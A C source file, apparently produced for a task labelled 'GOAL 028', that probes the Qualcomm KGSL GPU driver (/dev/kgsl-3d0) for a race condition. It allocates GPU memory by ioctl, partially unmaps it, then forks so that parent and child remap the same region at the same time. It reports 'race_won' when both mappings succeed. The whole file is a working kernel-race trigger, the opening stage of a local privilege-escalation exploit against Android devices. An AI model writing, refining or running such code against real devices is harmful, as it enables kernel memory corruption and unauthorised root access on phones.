/* Disposable diagnostic probe for GOAL 028 — original code, no device identifiers. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>

struct kgsl_gpumem_alloc_id {
    unsigned int id;
    unsigned int flags;
    unsigned long size;
    unsigned long mmapsize;
    unsigned long gpuaddr;
    unsigned long __pad[2];
};

struct kgsl_gpumem_free_id {
    unsigned int id;
    unsigned int pad;
};

#define IOCTL_KGSL_GPUMEM_ALLOC_ID 0xc0300934UL
#define IOCTL_KGSL_GPUMEM_FREE_ID  0x40080935UL
#define ITERS 256

static int g_fd;
static off_t g_off;
static long g_full;

int main(void) {
    const unsigned long pg = 4096;

    setvbuf(stdout, NULL, _IONBF, 0);

    g_fd = open("/dev/kgsl-3d0", O_RDWR | O_CLOEXEC);
    printf("open_rc=%d\n", g_fd);
    if (g_fd < 0) {
        printf("open_errno=%d\n", errno);
        return 1;
    }

    for (int it = 0; it < ITERS; it++) {
        struct kgsl_gpumem_alloc_id req;
        struct kgsl_gpumem_free_id fre;
        void *m1;
        int rc;

        memset(&req, 0, sizeof(req));
        req.size = 3 * pg;
        rc = ioctl(g_fd, IOCTL_KGSL_GPUMEM_ALLOC_ID, &req);
        if (rc != 0) {
            printf("iter%d alloc_rc=%d errno=%d\n", it, rc, errno);
            break;
        }

        g_off = (off_t)req.id << 12;
        g_full = (long)(req.mmapsize ? req.mmapsize : (3 * pg));
        if (g_full < 3 * (long)pg) {
            printf("iter%d mmapsize_small=%ld\n", it, g_full);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        m1 = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
        if (m1 == MAP_FAILED) {
            printf("iter%d mmap1_errno=%d\n", it, errno);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        munmap((char *)m1 + pg, pg);
        munmap(m1, pg);

        int go[2];
        int res[2];
        if (pipe(go) < 0 || pipe(res) < 0) {
            printf("iter%d pipe_errno=%d\n", it, errno);
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        pid_t p = fork();
        if (p < 0) {
            printf("iter%d fork_errno=%d\n", it, errno);
            close(go[0]); close(go[1]); close(res[0]); close(res[1]);
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        if (p == 0) {
            close(go[1]);
            close(res[0]);
            char c;
            read(go[0], &c, 1);
            close(go[0]);
            void *mc = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
            unsigned char okc = (mc != MAP_FAILED) ? 1 : 0;
            write(res[1], &okc, 1);
            close(res[1]);
            if (mc != MAP_FAILED) {
                munmap(mc, g_full);
            }
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            _exit(0);
        }

        close(go[0]);
        close(res[1]);
        write(go[1], "g", 1);
        close(go[1]);

        void *mp = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
        int okp = (mp != MAP_FAILED);
        int ep = okp ? 0 : errno;

        int st = 0;
        waitpid(p, &st, 0);
        unsigned char okc = 0;
        read(res[0], &okc, 1);
        close(res[0]);

        printf("iter%d parent=%d(%d) child=%d\n", it, okp ? 1 : -1, ep, okc ? 1 : 0);

        if (mp != MAP_FAILED) {
            munmap(mp, g_full);
        }
        munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);

        memset(&fre, 0, sizeof(fre));
        fre.id = req.id;
        ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);

        if (okp && okc) {
            printf("race_won iter=%d\n", it);
            break;
        }
    }

    close(g_fd);
    return 0;
}
